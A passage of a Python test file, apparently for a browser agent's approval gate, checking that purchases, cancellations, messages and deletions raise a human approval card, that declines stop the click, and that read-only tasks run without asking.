        ("S", "Blue shirt $20. Pay in 4 installments of $5. Size S M L Add to bag", "1"),
        ("+", "Your cart Pen $5.00 Order total $5.00 Checkout", "1"),
        ("OK", "Price range $10 - $500", "1"),
        ("OK", "Your order has shipped. Total $49.99", "1"),
        ("Proceed", "Your transfer of 480 EUR was completed.", "1"),
        ("OK", "Report Revenue Total $12,000. Paid $10,000. Open $2,000.", "1"),
        ("Update", "Invoice 12 Total $500 Cancel Update", "1"),
        ("Continue", "You are about to leave example.com.", "1"),
        ("Yes", "Do you want to view your files?", "1"),
        ("Next", "Sign up and you will be able to manage your profile.", ""),
        ("Yes", "Leave this page? Changes you made may not be saved.", "1"),
        # A page that is one long form asks nothing with the button of its menu.
        ("Economy", "Flights Buy now from $50. Pay later? " + "MUC to SFO $499. " * 100, ""),
        ("OK", "Example Maps wants to access your location", "1"),
        ("Transaction details", "", ""),
        ("Complete payment details", "", ""),
        ("Swap languages", "", ""),
        ("Zahlen und Fakten", "", ""),  # i18n-allow: a page label
    ],
)
def test_looking_and_editing_next_to_a_sum_stays_free(label, context, dialog):
    assert commit_step("click", {}, _button(label, context, in_dialog=dialog), PLAY) is None


@pytest.mark.parametrize(
    ("label", "context", "dialog", "kind"),
    [
        ("Submit", "Get $10 off your first order E-mail", "", "send"),
        ("Submit", "Request a quote Budget $500 - $1000 Name", "", "send"),
        ("Send", "New message To Bob Lunch was $12, I will pay you back tomorrow.", "1", "send"),
        ("Delete", "Delete this photo from your account?", "1", "delete"),
        ("Delete", "Delete the account manager role?", "1", "delete"),
    ],
)
def test_a_letter_or_a_contact_form_next_to_a_sum_moves_no_money(label, context, dialog, kind):
    step = commit_step("click", {}, _button(label, context, in_dialog=dialog), PLAY)
    assert step.kind == kind and step.severity == "ask"


@pytest.mark.parametrize("label", ["Create account", "Sign up", "Register", "Agree"])
def test_opening_an_account_gives_nobody_access_to_one(label):
    form = _button(label, "E-mail Password. One login to access your account on every device.")
    step = commit_step("click", {}, form, PLAY)
    assert step.kind == "accept" and step.severity == "ask"


def test_a_clock_that_ran_down_is_the_same_button_and_another_sum_is_not():
    assert says_the_same("Pay now (300s)", "PAY  NOW (288 s)", 12)
    assert says_the_same("Buy in 1:05", "Buy in 0:59", 5)
    assert says_the_same("Pay now (09:42)", "Pay now (09:30)", 12)
    assert says_the_same("14:32 left", "14:29 left", 3)
    for before, now, waited in (
        ("Pay $5", "Pay $900", 60), ("Buy pen", "Buy car", 60), ("Buy 1", "Buy 2", 60),
        ("Book 10:30", "Book 9:00", 60), ("Pay now (9s)", "Pay now (300s)", 60),
        # Another time or quantity, also when it fell by as much as the seconds that passed.
        ("Book 14:30", "Book 14:00", 31), ("Book 9:30", "Book 9:00", 31),
        ("Take the 14:05 train", "Take the 13:35 train", 60),
        ("Take the 14:07 train", "Take the 13:32 train", 60),
        ("Delete selected (12)", "Delete selected (3)", 9), ("Buy (5)", "Buy (3)", 10),
        ("Pay now (300s)", "Pay now (299s)", 60),
    ):
        assert not says_the_same(before, now, waited)


def test_one_yes_covers_the_confirming_click_of_the_same_action_only():
    memory = CommitMemory(window_s=120)
    first = commit_step("click", {}, CANCEL, PLAY)
    memory.note(first, approved=True, now=10.0)
    yes = _button("Yes", "Abo kündigen?", in_dialog="1")  # i18n-allow: page text
    confirm = commit_step("click", {}, yes, PLAY)
    assert memory.covers(confirm, now=20.0)
    assert not memory.covers(confirm, now=200.0)
    other_page = commit_step("click", {}, CANCEL, PLAY + "/google-one")
    assert not memory.covers(other_page, now=20.0)
    buy = commit_step("click", {}, _button("Buy now"), PLAY)
    assert not memory.covers(buy, now=20.0)


# ------------------------------------------------------------------ the worker's read


def _node(tag, text="", attrs=None, parent=None, ax_name=""):
    return SimpleNamespace(
        tag_name=tag,
        attributes=attrs or {},
        parent_node=parent,
        ax_node=SimpleNamespace(name=ax_name, role="") if ax_name else None,
        get_all_children_text=lambda: text,
    )


def test_the_worker_reads_label_and_dialog_text_from_the_page():
    page_text = "Abo kündigen?  SuperGrok 33,99 €/Monat"  # i18n-allow: page text
    dialog = _node("div", page_text, {"role": "dialog"})
    wrap = _node("div", "", parent=dialog)
    button = _node("button", "  Abo\n kündigen ", parent=wrap)  # i18n-allow: a page label
    target = describe_node(button)
    assert target["label"] == "Abo kündigen"  # i18n-allow: a page label
    assert target["context"] == "Abo kündigen? SuperGrok 33,99 €/Monat"  # i18n-allow
    icon = describe_node(_node("button", "", {"aria-label": "Delete"}, ax_name="Delete"))
    assert icon["label"] == "Delete" and icon["context"] == ""
    assert target["in_dialog"] == "1" and icon["in_dialog"] == ""
    form = _node("form", "Name Send", {})
    assert describe_node(_node("button", "Send", parent=form))["in_dialog"] == ""


async def test_the_worker_describes_an_indexed_click_and_never_fails_the_action():
    button = _node("button", "Buy now")

    async def by_index(index):
        assert index == 3
        return button

    session = SimpleNamespace(get_element_by_index=by_index)
    target = await describe_target({"click": {"index": 3}}, session, None)
    assert target["label"] == "Buy now"

    async def broken(index):
        raise RuntimeError("stale index")

    gone = SimpleNamespace(get_element_by_index=broken)
    assert await describe_target({"click": {"index": 3}}, gone, None) is None
    assert await describe_target({"scroll": {"down": True}}, session, None) is None

    points = []

    async def page():
        return SimpleNamespace(evaluate=_evaluate)

    async def _evaluate(script, point=None):
        if point is not None:
            points.append(point)
            return {"tag": "button", "label": "Pay now", "context": "", "field": ""}
        return {"tag": "button", "label": "Send", "context": "", "field": "text"}

    for keys in ("Enter", "Return", "return", "hi\n", "hi\r", "Space"):
        typed = await describe_target({"send_keys": {"keys": keys}}, session, page)
        assert typed["label"] == "Send"
    # Typing a line break into a field presses the submit control of its form.
    form = _node("form")
    form.children_nodes = [button]
    button.parent_node = form
    field = _node("input", "", {"name": "amount", "value": "4111 1111 1111 1111"}, form)

    async def the_field(index):
        return field

    session = SimpleNamespace(get_element_by_index=the_field)
    into = await describe_target({"input": {"index": 1, "text": "2\n"}}, session, None)
    assert into["submit"] == "Buy now" and into["label"] == ""
    # The button may stand outside its form, and another form before it.
    other, form.attributes = _node("form"), {"id": "f"}
    other.children_nodes = [_node("button", "Search", parent=other)]
    button.parent_node, button.attributes, form.children_nodes = None, {"form": "f"}, []
    body = _node("body")
    body.children_nodes = [other, form, button]
    other.parent_node = form.parent_node = button.parent_node = body
    into = await describe_target({"input": {"index": 1, "text": "2\n"}}, session, None)
    assert into["submit"] == "Buy now"
    # A model that clicks by coordinates names no element: the control under
    # the point is read, with the screenshot's pixels scaled to the viewport.
    scaled = SimpleNamespace(llm_screenshot_size=(1000, 500), _original_viewport_size=(2000, 1000))
    by_point = await describe_target(
        {"click": {"coordinate_x": 100, "coordinate_y": 50}}, scaled, page
    )
    assert by_point["label"] == "Pay now" and points == [[200, 100]]
    assert commit_step("click", {"coordinate_x": 100}, by_point, PLAY).kind == "buy"


# ------------------------------------------------------------------ the run


@pytest.fixture
async def rt(tmp_path, monkeypatch):
    from dodaios.society.runtime import SocietyRuntime

    monkeypatch.setattr("dodaios.core.config.get_jarvis_agent_secret", lambda _: None)
    runtime = SocietyRuntime(tmp_path, seed_starter_team=False)
    await runtime.ensure_started()
    runtime.browser.live.model_resolver = lambda _: SimpleNamespace(complete=lambda *_: None)

    async def execute(tool, args, **kwargs):
        return await tool.execute(args, None)

    runtime.browser.live.executor = SimpleNamespace(execute=execute)
    try:
        yield runtime
    finally:
        await runtime.close()


def _answer_cards(rt, *, approve, seen):
    """The person: answers each pending approval card once it shows up."""

    async def person():
        while True:
            for item in await rt.approvals.pending():
                seen.append(item)
                await rt.approvals.resolve(item.id, approve=approve)
            await asyncio.sleep(0.05)

    return asyncio.create_task(person())


async def _run_steps(rt, steps, *, task="Do it", trace="turn-1", agent=None):
    """Run ``execute_live`` for the lead with a browser that proposes ``steps``."""
    from dodaios.society.browser.bridge import execute_live

    applied, verdicts = [], []

    async def run(agent, *, action, **kwargs):
        for name, params, target in steps:
            async def apply(name=name, target=target):
                applied.append(name if target is None else target["label"])
                return {}

            verdict = await action(
                {"action": {name: params}, "url": PLAY, "target": target, "apply": apply}
            )
            verdicts.append(verdict)
            if not verdict["ok"]:
                raise RuntimeError(verdict["error"])
        return {"ok": True, "final_result": "done", "urls": [PLAY], "artifacts": []}

    rt.browser.live.run = run
    lead = agent or await rt.roster.get(rt.lead_id)
    result = await execute_live(
        rt, lead, rt.browser, {"task": task}, SimpleNamespace(trace_id=trace, config={})
    )
    return result, applied, verdicts


async def _cards(rt, steps, **kwargs):
    """The cards ``steps`` raise for a person who declines each, and what ran anyway."""
    seen = []
    person = _answer_cards(rt, approve=False, seen=seen)
    try:
        _, applied, _ = await _run_steps(rt, steps, **kwargs)
    finally:
        person.cancel()
    return seen, applied


SEND_FORM = _button("Send", type="submit", field="message", typing="1")


@pytest.mark.parametrize(
    ("name", "params", "target"),
    [
        # Every name and spelling of the key that sends or presses.
        ("send_keys", {"keys": "Return"}, SEND_FORM),
        ("send_keys", {"keys": "hi\n"}, SEND_FORM),
        ("send_keys", {"keys": "hi\r"}, SEND_FORM),
        ("input", {"index": 1, "text": "hi\n"}, _button("", tag="input", field="message")),
        ("input", {"index": 1, "text": "hi\n"}, {**_button("", tag="textarea"), "submit": "Send"}),
        ("send_keys", {"keys": "Space"}, _button("Buy now")),
        # Nobody can say what is pressed.
        ("send_keys", {"keys": "Return"}, None),
        ("send_keys", {"keys": "Enter"}, _button("", type="submit", field="message")),
        ("click", {"index": 1}, None),
        ("click", {"index": 1}, _button("", type="submit")),
        ("click", {"coordinate_x": 9, "coordinate_y": 9}, _button("Pay", tag="iframe")),
        ("browser_window_click", {"x": 9.0, "y": 9.0}, None),
        ("browser_window_key", {"key": "Enter"}, None),
        # A file is written.
        ("save_as_pdf", {"file_name": "copy"}, None),
    ],
)
async def test_every_way_to_press_a_control_asks_like_a_click_on_it(rt, name, params, target):
    seen, applied = await _cards(rt, [(name, params, target)])
    assert applied == [] and len(seen) == 1


async def test_a_press_the_worker_sent_no_target_for_asks_too(rt):
    from dodaios.society.browser.bridge import execute_live

    applied, seen = [], []

    async def run(agent, *, action, **kwargs):
        async def apply():
            applied.append(1)
            return {}

        await action({"action": {"click": {"index": 1}}, "url": PLAY, "apply": apply})
        return {"ok": True, "artifacts": []}

    rt.browser.live.run = run
    person = _answer_cards(rt, approve=False, seen=seen)
    lead = await rt.roster.get(rt.lead_id)
    try:
        await execute_live(
            rt, lead, rt.browser, {"task": "x"}, SimpleNamespace(trace_id="t", config={})
        )
    finally:
        person.cancel()
    assert applied == [] and len(seen) == 1


async def test_working_a_page_with_keys_and_unnamed_fields_stays_free(rt):
    field = _button("", tag="input", type="text", field="email")
    steps = [
        ("click", {"index": 1}, field),
        ("click", {"index": 2}, _button("", tag="a", href="/products/7")),
        ("click", {"index": 3}, _button("", tag="select", field="country")),
        # The same drawn by the page: a rich-text editor, a box, a list.
        *(("click", {"index": 5}, describe_node(_node("div", "", attrs))) for attrs in (
            {"contenteditable": ""}, {"contenteditable": "true"}, {"role": "checkbox"},
            {"role": "combobox"},
        )),
        ("input", {"index": 1, "text": "ada@example.org"}, field),
        ("input", {"index": 4, "text": "Street 1\nBerlin"},
         {**_button("", tag="textarea", field="address"), "submit": "Send"}),
        ("send_keys", {"keys": "hello there"}, {**SEND_FORM}),
        ("send_keys", {"keys": "PageDown"}, None),
        ("send_keys", {"keys": "Space"}, {"tag": "body", "label": ""}),
        ("send_keys", {"keys": "Enter"}, _button("", type="submit", field="search q")),
        ("send_keys", {"keys": "Enter"}, _button("Next", field="email", typing="1")),
    ]
    seen, applied = await _cards(rt, steps)
    assert seen == [] and len(applied) == len(steps)


async def test_a_read_task_runs_without_any_approval(rt):
    """(a) Search, open, read, fill a search form: nobody is asked."""
    steps = [
        ("navigate", {"url": "https://www.google.com/travel/flights"}, None),
        ("input", {"index": 2, "text": "MUC"}, None),
        ("click", {"index": 5}, _button("Business")),
        ("send_keys", {"keys": "Enter"}, _button("Search", field="search q")),
        ("click", {"index": 9}, _button("Search")),
        ("extract", {"query": "prices"}, None),
    ]
    result, applied, _ = await _run_steps(
        rt, steps, task="Search Google Flights MUC to SFO in business. Do not book anything."
    )
    assert result.success
    assert len(applied) == len(steps)
    assert await rt.approvals.items() == []
    assert "consequential" not in result.output


def test_the_wording_of_a_task_no_longer_gates_the_live_browser():
    """(a) "Do not book anything" used to read as a booking and ask up front."""
    from dodaios.society.browser.tool import BrowserTool

    live = BrowserTool(SimpleNamespace(), "jarvis", SimpleNamespace(_python=None))
    for task in (
        "Search business flights MUC to SFO. Do not book anything, no personal data.",
        "Cancel the SuperGrok subscription in Google Play",
    ):
        assert live.risk_tier_for_args({"task": task}) is None
    # The one-shot runner cannot pause inside a run: it still asks up front.
    one_shot = BrowserTool(SimpleNamespace(), "jarvis", SimpleNamespace(_python="python"))
    assert one_shot.risk_tier_for_args({"task": "Buy the ticket and pay"}) == "ask"


async def test_a_cancellation_asks_at_the_final_click_and_goes_on_after_yes(rt):
    """(b) The card names the click; the yes runs exactly that click."""
    seen = []
    person = _answer_cards(rt, approve=True, seen=seen)
    try:
        result, applied, _ = await _run_steps(
            rt,
            [
                ("navigate", {"url": PLAY}, None),
                ("click", {"index": 3}, _button("SuperGrok")),
                ("click", {"index": 7}, CANCEL),
                ("extract", {"query": "confirmation"}, None),
            ],
            task="Cancel SuperGrok in Google Play",
        )
    finally:
        person.cancel()
    assert result.success
    assert applied == ["navigate", "SuperGrok", "Abo kündigen", "extract"]  # i18n-allow
    assert len(seen) == 1
    card = seen[0]
    assert card.capability == "core:browser"
    assert 'Click "Abo kündigen" on play.google.com' in card.summary  # i18n-allow
    assert "SuperGrok 33,99 €/Monat" in card.summary
    assert card.action["commit"]["kind"] == "cancel"
    assert card.action["resume_in_place"] is True
    done = result.output["consequential"]
    assert [(row["label"], row["decision"]) for row in done] == [
        ("Abo kündigen", "approved")  # i18n-allow: a page label
    ]


async def test_one_action_is_one_card_and_another_subscription_asks_again(rt):
    """Explicitly asked for: one confirmation per action, never a loop of cards."""
    seen = []
    person = _answer_cards(rt, approve=True, seen=seen)
    other = PLAY + "/google-one"
    from dodaios.society.browser.bridge import execute_live

    applied = []

    async def run(agent, *, action, **kwargs):
        for url, target in (
            (PLAY, CANCEL),
            (PLAY, _button("Ja, kündigen", "Abo kündigen?")),  # i18n-allow: a page label
            (other, CANCEL),
        ):
            async def apply(label=target["label"]):
                applied.append(label)
                return {}

            verdict = await action(
                {"action": {"click": {"index": 1}}, "url": url, "target": target, "apply": apply}
            )
            assert verdict["ok"]
        return {"ok": True, "urls": [PLAY, other], "artifacts": []}

    rt.browser.live.run = run
    lead = await rt.roster.get(rt.lead_id)
    try:
        result = await execute_live(
            rt, lead, rt.browser, {"task": "Cancel both"},
            SimpleNamespace(trace_id="t", config={}),
        )
    finally:
        person.cancel()
    assert result.success and len(applied) == 3
    assert len(seen) == 2


async def test_a_no_clicks_nothing_and_says_which_click_was_refused(rt):
    """(c) Declined: the click never runs and the result names it."""
    seen = []
    person = _answer_cards(rt, approve=False, seen=seen)
    try:
        result, applied, verdicts = await _run_steps(
            rt,
            [("navigate", {"url": PLAY}, None), ("click", {"index": 7}, CANCEL)],
            task="Cancel SuperGrok in Google Play",
        )
    finally:
        person.cancel()
    assert not result.success
    assert applied == ["navigate"]
    assert len(seen) == 1
    assert result.output["reason"] == "declined"
    assert result.output["consequential"][0]["decision"] == "declined"
    assert "declined" in result.error and "Abo kündigen" in result.error  # i18n-allow
    assert "Nothing was clicked" in result.error
    assert verdicts[-1]["ok"] is False
    # The refusal holds for the rest of this turn: no second try on another way.
    again, applied_again, _ = await _run_steps(rt, [("navigate", {"url": PLAY}, None)])
    assert not again.success and applied_again == []


@pytest.mark.parametrize("note", ["", "taken_over"])
async def test_a_call_that_was_still_starting_does_not_outlive_the_no(rt, note):
    """Two browser calls of one turn: the second looks up its model while the person answers."""
    from dodaios.society.browser.bridge import execute_live

    answered, applied = threading.Event(), []

    async def run(agent, *, task, action, **kwargs):
        async def apply():
            applied.append(task)
            return {}

        target = CANCEL if task == "first" else _button("Next")
        verdict = await action(
            {"action": {"click": {"index": 1}}, "url": PLAY, "target": target, "apply": apply}
        )
        if not verdict["ok"]:
            raise RuntimeError(verdict["error"])
        return {"ok": True, "artifacts": []}

    def slow_model(_agent):
        answered.wait(10)
        return SimpleNamespace(complete=lambda *_: None)

    rt.browser.live.run = run
    lead = await rt.roster.get(rt.lead_id)
    ctx = SimpleNamespace(trace_id="one-turn", config={})
    first = asyncio.create_task(execute_live(rt, lead, rt.browser, {"task": "first"}, ctx))
    async with asyncio.timeout(10):
        while not (rows := await rt.approvals.pending()):  # noqa: ASYNC110 -- as the card does
            await asyncio.sleep(0.02)
    rt.browser.live.model_resolver = slow_model
    second = asyncio.create_task(execute_live(rt, lead, rt.browser, {"task": "second"}, ctx))
    await asyncio.sleep(0.05)
    await rt.approvals.resolve(rows[0].id, approve=False, note=note)
    assert not (await first).success
    answered.set()
    assert not (await second).success
    assert applied == []


async def test_an_unanswered_card_is_a_next_action_not_a_dead_error(rt, monkeypatch):
    """(d) Nobody answered: the result says what waits and what to do."""

    async def nobody(runtime, approval_id, session, **_):
        await runtime.approvals.resolve(approval_id, approve=False, note="Browser task ended")
        return False

    monkeypatch.setattr("dodaios.society.browser.bridge.wait_for_browser_approval", nobody)
    result, applied, _ = await _run_steps(rt, [("click", {"index": 7}, CANCEL)])
    assert not result.success and applied == []
    assert result.output["reason"] == "approval_required"
    assert "Nobody answered" in result.error and "Abo kündigen" in result.error  # i18n-allow
    assert "call society_browser again" in result.error


async def test_an_agent_in_bypass_commits_without_a_card_and_the_result_says_so(rt):
    from dodaios.society.browser.bridge import execute_live

    agent, _ = await rt.roster.create(name="Free hand", provider="openai")
    assert str(agent.approval_mode) == "bypass"

    async def run(agent, *, action, **kwargs):
        async def apply():
            return {}

        verdict = await action(
            {"action": {"click": {"index": 1}}, "url": PLAY, "target": CANCEL, "apply": apply}
        )
        assert verdict["ok"]
        return {"ok": True, "artifacts": []}

    rt.browser.live.run = run
    result = await execute_live(
        rt, agent, rt.browser, {"task": "Cancel"}, SimpleNamespace(trace_id="t", config={})
    )
    assert result.success
    assert await rt.approvals.items() == []
    assert result.output["consequential"][0]["by"] == "bypass"


# ------------------------------------------------------------------ the tool's own gate


async def _lead_browser(rt, monkeypatch, *, mode="bypass", ran=None):
    from dodaios.society.surface import browser_tool_for_session

    session = SimpleNamespace(
        session_id="root-chat", surface="jarvis", provider="p", model="m", permission_mode=mode
    )
    rt.chat_service = lambda: SimpleNamespace(store=SimpleNamespace(get_session=lambda _: session))

    async def execute(runtime, caller, jobs, args, ctx, *, read_only=False):
        if ran is not None:
            ran.append(args["task"])
        return ToolResult(True, {"ok": True}, None)

    monkeypatch.setattr("dodaios.society.browser.bridge.execute_live", execute)
    tool = await browser_tool_for_session("root-chat")
    assert tool is not None
    return tool


async def test_a_read_task_in_a_bypass_chat_starts_without_a_gate(rt, monkeypatch):
    """(a) The case of 2026-11-16: it ended in ``fresh approval required``."""
    ran = []
    tool = await _lead_browser(rt, monkeypatch, ran=ran)
    task = "Search Google Flights for business flights MUC to SFO. Do not book anything."
    assert tool.risk_tier_for_args({"task": task}) == "monitor"
    # What the chat's bridge hands the gate in Bypass.
    result = await tool.execute({"task": task}, SimpleNamespace(approved_by="chat-bypass"))
    assert result.success and ran == [task]
    assert await rt.approvals.items() == []


async def test_a_rule_that_asks_raises_no_gate_in_a_bypass_chat(rt, monkeypatch):
    ran = []
    await rt.roster.update(rt.lead_id, {"approval_rules": {"require_approval": ["core:browser"]}})
    tool = await _lead_browser(rt, monkeypatch, ran=ran)
    result = await tool.execute({"task": "Read"}, SimpleNamespace(approved_by="chat-bypass"))
    assert result.success and ran == ["Read"] and await rt.approvals.items() == []


async def test_a_gate_that_wants_a_person_raises_the_card_itself(rt, monkeypatch):
    """(d) A policy that asks never ends in a bare error: it asks, then runs."""
    ran, seen = [], []
    await rt.roster.update(rt.lead_id, {"approval_rules": {"require_approval": ["core:browser"]}})
    tool = await _lead_browser(rt, monkeypatch, mode="ask", ran=ran)
    person = _answer_cards(rt, approve=True, seen=seen)
    try:
        result = await tool.execute(
            {"task": "Read the headline", "url": "https://example.org"},
            SimpleNamespace(approved_by="chat-bypass", trace_id="t"),
        )
    finally:
        person.cancel()
    assert result.success and ran == ["Read the headline"]
    assert len(seen) == 1
    assert seen[0].summary == "society_browser: Read the headline; https://example.org"
    assert seen[0].action["chat_session_id"] == "root-chat"


async def test_a_declined_or_unanswered_gate_says_what_was_asked(rt, monkeypatch):
    """(d) Declined or unanswered: what was asked, the approval id, the next step."""
    from dodaios.society import surface

    ran, seen = [], []
    await rt.roster.update(rt.lead_id, {"approval_rules": {"require_approval": ["core:browser"]}})
    tool = await _lead_browser(rt, monkeypatch, mode="ask", ran=ran)
    person = _answer_cards(rt, approve=False, seen=seen)
    try:
        declined = await tool.execute(
            {"task": "Read the headline"}, SimpleNamespace(approved_by="chat-bypass")
        )
    finally:
        person.cancel()
    assert not declined.success and ran == []
    assert declined.output["reason"] == "declined"
    assert declined.output["approval_id"] == seen[0].id
    assert "Read the headline" in declined.error

    monkeypatch.setattr(surface, "IN_PLACE_APPROVAL_TIMEOUT_S", 0.2)
    silent = await tool.execute(
        {"task": "Read the headline"}, SimpleNamespace(approved_by="chat-bypass")
    )
    assert not silent.success and ran == []
    assert silent.output["reason"] == "approval_required"
    assert silent.output["approval_id"]
    assert "Read the headline" in silent.output["what"]
    assert "call the tool again" in silent.output["next_action"]
    for result in (declined, silent):
        assert "fresh approval required" not in str(result.error)
    # No card stays open for a call that has already returned.
    assert await rt.approvals.pending() == []


# ------------------------------------------------------------------ real blockers


def test_a_run_stopped_at_a_sign_in_or_a_check_names_the_next_step():
    tools = {"takeover_tool": "request_browser_takeover", "login_tool": "society_request_login"}
    login = blocker_hint(
        {"ok": False, "final_result": "The page asks to sign in to Google.",
         "urls": ["https://accounts.google.com/signin"]},
        **tools,
    )
    assert login["blocked_on"] == "login"
    assert login["page"] == "https://accounts.google.com/signin"
    assert "request_browser_takeover" in login["next_action"]
    assert "society_request_login" in login["next_action"]
    code = blocker_hint({"ok": False, "errors": ["Needs the 2FA verification code"]}, **tools)
    assert code["blocked_on"] == "two_factor"
    check = blocker_hint({"ok": False, "final_result": "A CAPTCHA blocks the page"}, **tools)
    assert check["blocked_on"] == "human_verification"
    assert blocker_hint({"ok": True, "final_result": "Signed in and read it"}, **tools) is None
    assert blocker_hint({"ok": False, "error": "Model timed out"}, **tools) is None


async def test_the_planner_reads_the_next_step_instead_of_a_bare_retry(monkeypatch):
    import json

    import mcp.types as types

    from dodaios.mcp import dodaios_tools_server as server

    tool = SimpleNamespace(
        name="society_browser", description="Browser", risk_tier="monitor",
        is_action_tool=True, input_schema={"type": "object"},
    )
    blocked = {"ok": False, "blocked_on": "login", "next_action": "Call request_browser_takeover"}

    async def execute(name, args, request):
        return ToolResult(False, blocked, "Browser task did not complete successfully")

    monkeypatch.setattr(
        server, "_gateway", lambda: SimpleNamespace(catalog=lambda: [tool], execute=execute)
    )
    request = types.CallToolRequest(
        params=types.CallToolRequestParams(name="society_browser", arguments={"task": "Read"})
    )
    response = await server.build_server().request_handlers[types.CallToolRequest](request)
    body = json.loads(response.root.content[0].text)
    assert body["retry"] == "Call request_browser_takeover"
    assert body["result"]["blocked_on"] == "login"


# ------------------------------------------------------------------ the card in the chat


async def test_the_conversation_shows_the_card_and_how_it_ended(rt, monkeypatch):
    """The ask used to wait in the browser panel only; the chat showed nothing."""
    notices, seen = [], []

    async def post(agent, payload):
        notices.append((agent.agent_id, payload))

    monkeypatch.setattr(rt, "post_chat_notice", post)
    person = _answer_cards(rt, approve=True, seen=seen)
    try:
        result, _, _ = await _run_steps(rt, [("click", {"index": 7}, CANCEL)])
    finally:
        person.cancel()
    assert result.success
    assert [payload["kind"] for _, payload in notices] == [
        "approval_request", "approval_request_done",
    ]
    agent_id, card = notices[0]
    assert agent_id == rt.lead_id
    assert card["approval_id"] == seen[0].id and card["status"] == "pending"
    assert card["label"] == "Abo kündigen"  # i18n-allow: a page label
    assert card["where"] == "play.google.com"
    assert "SuperGrok 33,99 €/Monat" in card["detail"]
    assert card["browser"] is True
    assert notices[1][1] == {
        "kind": "approval_request_done", "approval_id": seen[0].id, "status": "approved",
    }


async def test_a_gate_card_in_the_conversation_closes_as_declined(rt, monkeypatch):
    notices, seen = [], []

    async def post(agent, payload):
        notices.append(payload)

    monkeypatch.setattr(rt, "post_chat_notice", post)
    await rt.roster.update(rt.lead_id, {"approval_rules": {"require_approval": ["core:browser"]}})
    tool = await _lead_browser(rt, monkeypatch, mode="ask")
    person = _answer_cards(rt, approve=False, seen=seen)
    try:
        result = await tool.execute(
            {"task": "Read the headline"}, SimpleNamespace(approved_by="chat-bypass")
        )
    finally:
        person.cancel()
    assert not result.success
    assert notices[0]["kind"] == "approval_request"
    assert notices[0]["text"] == "society_browser: Read the headline"
    assert notices[-1] == {
        "kind": "approval_request_done", "approval_id": seen[0].id, "status": "declined",
    }


# ------------------------------------------------------------------ money, accounts, the dark web


#: Asks only for what no standing rule covers.
_RULE = {"always_allow": ["core:browser"], "require_approval": []}


async def _ruled_agent_run(rt, steps, task="Do it"):
    """An agent in Ask whose rules let every browser step run that a rule can cover."""
    return await _agent_run(rt, steps, task, approval_mode="ask", approval_rules=_RULE)


async def _agent_run(rt, steps, task="Do it", **changes):
    """An agent, in Bypass by default, runs ``steps`` (``(url, name, params, target)``)."""
    from dodaios.society.browser.bridge import execute_live

    agent, _ = await rt.roster.create(name="Free hand", provider="openai")
    if changes:
        agent = await rt.roster.update(agent.agent_id, changes)
    assert str(agent.approval_mode) == changes.get("approval_mode", "bypass")
    applied, verdicts = [], []

    async def run(agent, *, action, **kwargs):
        for url, name, params, target in steps:
            async def apply(name=name):
                applied.append(name)
                return {}

            verdict = await action(
                {"action": {name: params}, "url": url, "target": target, "apply": apply}
            )
            verdicts.append(verdict)
            if not verdict["ok"]:
                raise RuntimeError(verdict["error"])
        return {"ok": True, "artifacts": []}

    rt.browser.live.run = run
    result = await execute_live(
        rt, agent, rt.browser, {"task": task}, SimpleNamespace(trace_id="t", config={})
    )
    return result, applied, verdicts


async def test_a_purchase_asks_whatever_rule_stands(rt):
    """Buying with the card asks in every mode but Bypass, whatever rule stands."""
    seen = []
    person = _answer_cards(rt, approve=True, seen=seen)
    try:
        result, applied, _ = await _ruled_agent_run(
            rt,
            [("https://shop.example/checkout", "click", {"index": 4},
              _button("Place your order", "Total 49,99 €"))],
        )
    finally:
        person.cancel()
    assert result.success and applied == ["click"]
    assert len(seen) == 1
    assert seen[0].action["commit"]["kind"] == "buy"
    assert seen[0].action["commit"]["severity"] == "confirm"
    assert result.output["consequential"][0]["by"] == "user"


async def test_a_purchase_in_bypass_runs_without_a_card(rt):
    result, applied, _ = await _agent_run(
        rt,
        [("https://shop.example/checkout", "click", {"index": 4},
          _button("Place your order", "Total 49,99 \u20ac"))],
    )
    assert result.success and applied == ["click"]
    assert await rt.approvals.items() == []
    assert result.output["consequential"][0]["by"] == "bypass"


async def test_a_standing_always_allow_does_not_silence_a_purchase(rt):
    await rt.roster.update(rt.lead_id, {"approval_rules": {"always_allow": ["core:browser:*"]}})
    seen = []
    person = _answer_cards(rt, approve=False, seen=seen)
    try:
        result, applied, _ = await _run_steps(
            rt, [("click", {"index": 4}, _button("Buy now"))], task="Buy it"
        )
    finally:
        person.cancel()
    assert not result.success and applied == [] and len(seen) == 1


async def test_a_message_in_bypass_still_runs_without_a_card(rt):
    result, applied, _ = await _agent_run(
        rt, [("https://mail.example/", "click", {"index": 2}, _button("Send"))]
    )
    assert result.success and applied == ["click"]
    assert await rt.approvals.items() == []


@pytest.mark.parametrize(
    ("asking", "rule", "asks"),
    [(True, "", True), (True, "core:browser", False), (False, "", False)],
)
async def test_a_message_in_a_run_nobody_watches_asks_unless_a_rule_or_bypass_answers(
    rt, asking, rule, asks
):
    """``asking``: a chat that asks set the routine up, so the agent's Bypass does not count."""
    steps = [
        ("https://mail.example/", "navigate", {"url": "https://mail.example/"}, None),
        ("https://mail.example/", "input", {"index": 1, "text": "Hi"}, _button("Text")),
        ("https://mail.example/", "click", {"index": 2}, _button("Send")),
    ]
    rules = {"always_allow": [rule] if rule else [], "require_approval": []}
    with asks_first(asking), autonomy_origin("routine", task_id="t1"):
        async with asyncio.timeout(5):  # nobody answers, so it does not wait for anybody
            result, applied, _ = await _agent_run(rt, steps, approval_rules=rules)
    assert result.success is not asks
    assert applied == ["navigate", "input", *([] if asks else ["click"])]
    waiting = await rt.approvals.pending()
    assert len(waiting) == int(asks)
    if not asks:
        return
    assert result.output["reason"] == "approval_required" and "approval queue" in result.error
    call = waiting[0].action["call"]
    assert call["name"] == "society_browser" and call["args"] == {"task": "Do it"}
    # The person said yes: the task starts again and takes that step, no other one.
    await rt.approvals.resolve(waiting[0].id, approve=True)
    seen = []
    person = _answer_cards(rt, approve=False, seen=seen)
    others = [("https://mail.example/", "click", {"index": 3}, _button("Delete account"))]
    try:
        with asks_first(), autonomy_origin("routine", task_id="t1", **yes_refs(call)):
            result, applied, _ = await _agent_run(rt, [*steps, *others])
    finally:
        person.cancel()
    assert applied == ["navigate", "input", "click"] and not result.success and len(seen) == 1


_YES = {
    "name": "society_browser", "args": {"task": "Do it"}, "step": 'Click "Send" on mail.example',
}


@pytest.mark.parametrize(("second", "asked"), [
    (_button("Send"), True),  # the same line again is another recipient
    (_button("Send to everyone"), True),
    (_button("Send message", "To: mallory", in_dialog="1"), True),  # another message's window
    ({**_button("Enter", "Another text"), "type": "composer"}, True),
    (_button("Yes", "Send this message?", in_dialog="1"), False),  # it confirms the first one
])
